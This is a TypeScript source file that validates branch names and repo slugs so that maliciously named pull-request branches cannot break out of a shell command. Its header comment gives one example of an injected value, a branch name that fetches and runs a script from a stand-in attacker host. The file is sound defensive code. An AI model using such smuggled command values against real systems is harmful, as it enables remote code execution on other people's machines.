/**
 * Safety guards for values that GitHub — not the local user — controls and that
 * then flow, verbatim, into a command string run through a shell (see
 * command-runner: `spawn(cmd, { shell: true })`, and the `{branch}`/`{repo}`
 * substitution in command/template).
 *
 * The substitution contract is deliberately "no quoting; that's the user's
 * job", which is fine for values the user typed. But a *reviewer* worktree is
 * cut for someone else's PR, and its branch is that PR's `headRefName` — chosen
 * by whoever opened the PR. Git's ref grammar forbids spaces, `~`, `^`, `:`,
 * `?`, `*`, `[`, `\` and control chars, but it still permits `;`, `$`, `` ` ``,
 * `(`, `)`, `|`, `&`, `<`, `>`, `{`, `}`, `!`, `#`, quotes — every character you
 * need to break out of a shell command. A PR branch named
 * `pr/$(curl -s evil.sh|sh)` is a perfectly valid ref, so adopting/reviewing it
 * would run that substitution string in a shell on the reviewer's machine.
 *
 * These guards reject such values at the boundary, before they can reach a
 * shell. The allowlists are intentionally conservative supersets of every
 * real-world branch/repo name (`feature/foo`, `release-1.2.3`, `user@thing`,
 * `foo+bar`, `owner/repo`) while excluding all shell metacharacters.
 */

/**
 * Characters permitted in a branch name that reaches a shell. A superset of
 * real git branches, chosen to exclude every shell metacharacter: no `;`, `$`,
 * backtick, `(`, `)`, `|`, `&`, `<`, `>`, `{`, `}`, `[`, `]`, `!`, `#`, `*`,
 * `?`, `~`, `=`, quotes, backslash or whitespace survive it.
 */
const SAFE_BRANCH_PATTERN = /^[A-Za-z0-9._/@+-]+$/;

/** `owner/repo` as GitHub allows it: two path segments of a safe charset. */
const SAFE_REPO_PATTERN = /^[A-Za-z0-9._-]+\/[A-Za-z0-9._-]+$/;

/** True iff `branch` is safe to substitute into a shell-run command verbatim. */
export function isSafeBranchName(branch: string): boolean {
  return branch.length > 0 && branch.length <= 255 && SAFE_BRANCH_PATTERN.test(branch);
}

/** True iff `repo` is a well-formed `owner/repo` slug with no shell metacharacters. */
export function isSafeRepoSlug(repo: string): boolean {
  return repo.length > 0 && repo.length <= 255 && SAFE_REPO_PATTERN.test(repo);
}

/**
 * Throw if `branch` could break out of a shell command. Call this before any
 * code path substitutes a branch into a command run with `shell: true`,
 * especially one whose branch originates from a PR (i.e. from GitHub).
 */
export function assertSafeBranchName(branch: string): void {
  if (!isSafeBranchName(branch)) {
    throw new Error(
      `Refusing to run a shell command for branch ${JSON.stringify(branch)}: ` +
        'it contains characters that are unsafe to pass to a shell. This can ' +
        'happen with a maliciously-named PR branch.',
    );
  }
}
